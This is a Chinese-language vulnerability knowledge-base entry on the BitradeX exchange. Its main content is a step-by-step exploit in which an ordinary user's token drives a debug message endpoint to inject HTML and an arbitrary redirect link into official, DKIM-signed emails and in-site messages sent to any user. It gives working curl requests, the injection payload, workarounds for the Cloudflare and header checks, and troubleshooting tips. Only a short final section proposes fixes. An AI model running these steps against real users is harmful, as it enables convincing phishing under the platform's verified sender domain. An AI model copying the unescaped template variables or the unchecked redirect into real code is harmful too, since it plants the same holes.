# BitradeX OTC debug 消息 variables 注入：官方品牌邮件 HTML 注入 + 站内信 webClickUrl 任意跳转

> 本条是 KB #614（`bitradex-app-otc-debug-message-scene-unauth-abuse`，任意普通用户 token 跨 uid 投递消息）的**危害升级**，不是重复条目：
> #614 证明的是「能不能投递、uid 是否绑定」，本条证明的是「注入内容在官方邮件/站内信里如何落地与消费」。
> 入口、token 要求、UA/请求头约束与 #614 相同。

## 1. 结论

任一普通用户（`accountLevel=1`）的 accessToken，向 `POST /v1/otc/debug/v1/message/send`
提交 `channels:["IM","EMAIL"]` 与受控 `variables` 时：

1. `variables.orderIdMark` 等字段中的 HTML 标签被服务端**不做 HTML 转义**地拼进官方品牌邮件模板
   （实测模板 `max-width:780px`），收件人收到的原始 MIME `text/html` 中出现裸 `<b>` / `<a href>`；
2. `variables.webClickUrl` 被**原样写入收件人站内信记录的 `webClickUrl` 字段**；
3. 前端 `messages` 页点击该记录时：`window.location.href = Util.jumpMessage(webClickUrl)`，
   `jumpMessage` 只匹配 `http(s)://...` 并替换 `__h5host__/__pathLang__/__lang__/__currency__` 占位符，
   **没有 origin 白名单** → 任意 http(s) 外链跳转；
4. 邮件经 AWS SES 发出，`From` 为官方发件域（实测 `service@cs-otp.bitradex.biz`），
   同时带 `d=cs-otp.bitradex.biz` 与 `d=amazonses.com` 两段 DKIM 签名；
   正文里的攻击者链接会被 SES 点击跟踪包装为 `https://<id>.r.ap-northeast-1.awstrack.me/L0/https:%2F%2F<attacker>/...`，
   解包后仍指向攻击者站点。

结果：攻击者可向平台任意用户投递「官方发件域、官方模板、正文含可点击攻击者链接或任意 HTML」的通知，
用于凭据钓鱼 / 恶意下载诱导；站内信是第二条同源点击跳转面。

## 2. 前置条件

- 任一普通用户 `accessToken`：`Authorization: Bearer <JWT>`，`accountLevel=1` 即可，**不需要管理员/2FA/角色校验**。
- 目标收件人 `uid`：任意存在的平台用户（`uid` 与 token 主体无绑定）。
- 浏览器 `User-Agent`（Chrome/131 之类），否则 Cloudflare 返回 456。
- 直连 `https://app.bitradex.ai`；`www.bitradex.ai` 同网关但部分路径 444。
- `Content-Type: application/json`。
- **不要带 `user-id` / `account-id` 头**：该网关对非空 `user-id` 统一返回 499 Illegal request。
- 闭环验证需自控两个普通账号 A（发）/ B（收）与 B 的自控邮箱；限速 ≥3s，一次写即可。

## 3. 复现

### 3.1 阴性对照：确认仅需登录态

```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='https://app.bitradex.ai'

curl -sk --noproxy '*' -A "$UA" "$BASE/v1/otc/debug/v1/message/scenes"
# 期望 200 {"code":401,"msg":"Login expired..."} / {"code":401,"msg":"Token expire."}
```

### 3.2 拉取模板编码与默认变量（首次打目标时做）

```bash
curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $TOKEN_A" \
  "$BASE/v1/otc/debug/v1/message/scenes"
# 200 {"code":0,"data":[{"scene":"order_create","templateCode":"otc_order_create_notice",
#      "defaultChannels":["IM","EMAIL"],"defaultVariables":{...}}, ...]}
```

### 3.3 注入发送（A 的 token → B 的 uid）

```bash
curl -sk --noproxy '*' -A "$UA" -X POST \
  -H "Authorization: Bearer $TOKEN_A" \
  -H 'Content-Type: application/json' \
  "$BASE/v1/otc/debug/v1/message/send" \
  -d '{
    "uid": <B的uid>,
    "templateCode": "otc_order_create_notice",
    "channels": ["IM", "EMAIL"],
    "variables": {
      "orderId": "11802001",
      "orderIdMark": "ARTX11802H <b>ARTX11802H</b><a href=\"https://example.com/artx\">ARTX11802CLICK</a>",
      "webClickUrl": "https://example.com/artx-webclick11802",
      "cryptoAmount": "0.01",
      "cryptoUnit": "USDT",
      "fiatAmount": "0.1",
      "fiatUnit": "CNY",
      "finishedAt": "2026-11-30 00:00"
    }
  }'
# 期望 200 {"code":0,"data":{},"msg":"Success."}
```

### 3.4 站内信回读（用 B 自己的 token，关键判据）

```bash
curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $TOKEN_B" \
  "$BASE/v1/message/private/user-letter/list?pageNo=1&pageSize=4"
```

实测回读（节选，字段原样）：

```json
{
  "code": 0,
  "data": {
    "total": 12,
    "list": [
      {
        "id": "7523980168282077184",
        "title": "OTC Order Created Notice",
        "webClickUrl": "https://example.com/artx-webclick11802",
        "content": "You created OTC order 11802001(ARTX11802H <b>ARTX11802H</b><a href=\"https://example.com/artx\">ARTX11802CLICK</a>), 0.01 USDT, payable 0.1 CNY. Complete payment before 2026-11-30 00:00, auto cancel if expired."
      }
    ]
  }
}
```

判据：

- `total` 增加；
- 新记录 `webClickUrl` 与注入值逐字相同；
- `content` 中原样出现 `<b>` / `<a href>` 字面量（未被转义成 `&lt;`）。

### 3.5 前端消费链（代码级判据）

`messages.js` 点击记录时（未读会先调已读接口，随后同样跳转）：

```js
onClick: () => {
  if (isRead) {
    webClickUrl && (window.location.href = Util.jumpMessage(webClickUrl));
  } else {
    markRead({ userLetterId: id }).then(() => {
      webClickUrl && (window.location.href = Util.jumpMessage(webClickUrl));
      ...
    });
  }
}
```

`_app-*.js` 中的 `jumpMessage`：

```js
jumpMessage: e => /http[s]{0,1}:\/\/([\w.]+\/?)\S*/.test(e)
  ? p.replaceUrlParameter(e)
  : p.getUrl(e)

replaceUrlParameter: e => {
  let t = {
    __h5host__: p.getOrigin("", { noProtocol: true }),
    __pathLang__: s.A.intl.locale,
    __lang__: s.A.getLangCode() || "en",
    __currency__: "usd"
  };
  let n = RegExp("(" + Object.keys(t).join("|") + ")", "g");
  return e.replace(n, e => t[e]);
}
```

`replaceUrlParameter` 只替换 4 个占位符，返回值直接赋给 `window.location.href`，**无 origin/域名白名单**。

### 3.6 邮件侧取证（自控邮箱，取原始 MIME）

不要只看网页版渲染结果，必须取 `.eml` 原文：

```bash
# 从自控邮箱的 API 导出原始 MIME（示例用 mail.tm）
# GET /messages/<id>/source 或 /messages/<id> 取 text/html 原文
```

实测关键头与正文：

```
Return-Path: <010601a1aa306625-...-000000@service.cs-otp.bitradex.biz>
Received: from h153-227.smtp-out.ap-northeast-1.amazonses.com
DKIM-Signature: v=1; a=rsa-sha256; ...; d=cs-otp.bitradex.biz;
DKIM-Signature: v=1; a=rsa-sha256; ...; d=amazonses.com;
From: "BitradeX.com" <service@cs-otp.bitradex.biz>
Subject: OTC Order Created Notice
Content-Type: text/html; charset=utf-8

Order ID: 11802001 (Last 4 digits ARTX11802H <b>ARTX11802H</b><a href="https://dg3kbf6i.r.ap-northeast-1.awstrack.me/L0/https:%2F%2Fexample.com%2Fartx/...">ARTX11802CLICK</a>)
```

判据：

1. `From` 为官方发件域，DKIM `d=` 为官方域 + `amazonses.com`（双签名通过）；
2. `text/html` 正文含**未转义**的 `<b>`、`<a href>`；
3. 攻击者链接被 SES 包装为 `awstrack.me/L0/https:%2F%2F<attacker>/...`，解包后仍指向攻击者站点；
4. 模板为官方品牌样式（实测 `max-width:780px`），收件人无法从外观分辨真伪。

## 4. 判定矩阵

| 观察点 | 阴性/对照 | 成立条件 |
|---|---|---|
| `/message/scenes` 无 token | `{"code":401,...}` | 仅需登录态 |
| `send` 响应 | `code != 0` | `HTTP 200 + {"code":0,"msg":"Success."}` |
| B 的站内信列表 | 无新增 | `total+1`，新记录 `webClickUrl` == 注入 URL，`content` 含裸标签 |
| 邮件原始 MIME | 无裸标签 / From 非官方 | `text/html` 含 `<b>/<a href>`，From/DKIM 为官方域 |
| 前端点击 | — | `window.location.href` 被赋为攻击者 URL（无 origin 白名单） |

## 5. 常见失败原因

1. **401 Token expire / Login expired**：token 过期；或误把 `Bearer ` 前缀重复拼进 token。
2. **Cloudflare 456 / 403 / 444**：缺浏览器 UA，或走了 `www` 前置被拦；改直连 `app.bitradex.ai` + 完整 Chrome UA。
3. **499 Illegal request**：带了 `user-id` / `account-id` 头，去掉。
4. **`code` 非 0**：`templateCode` 与 `/message/scenes` 返回不一致，或该通道未启用；先拉 scenes 核对 `defaultChannels` / `defaultVariables`。
5. **回读没有新记录**：回读账号不是请求体里的 `uid`；或只发了 `EMAIL/PUSH`（站内信需含 `IM` 通道）。必须用收件人 token 回读。
6. **邮件没收到**：查垃圾箱 / SES 抑制名单 / 发送频率限制。
7. **渲染后看不到标签**：部分部署/模板可能对特定字段做转义；以**原始 MIME 中的裸标签**为准，渲染后不可见不算成立。
8. **只凭 `code:0` 下结论**：不够。必须同时具备「收件方回读」与「原始 MIME」两项证据。

## 6. 影响与边界

- 任意注册用户可冒充官方通知，向全站任意 uid 投递含攻击者链接/HTML 的品牌邮件与可点击站内信；
- 可配合 uid 批量导出接口做定向/批量钓鱼；
- 邮件走官方 SES 与官方 DKIM 域，收件方与邮件网关难以从发件域识别伪造；
- 站内信 `webClickUrl` 提供第二条同源跳转面（可在官方 App/站内直接点击）；
- 验证时仅对自控账号发送，禁止对真实用户批量投递或做资金动作。

## 7. 修复建议（防守方）

- `variables` 全字段服务端输出编码（HTML entity），或改用结构化占位符白名单，禁止原样拼接；
- `webClickUrl` 强制校验为平台自有域名（协议 + host 白名单），前端 `jumpMessage` 再做一次同源校验；
- debug 消息接口移到内网/独立鉴权域，增加角色校验、uid 绑定、通道白名单、频控与审计；
- 邮件模板对变量做上下文相关的转义（text/html 上下文分别处理），并加内容安全扫描。
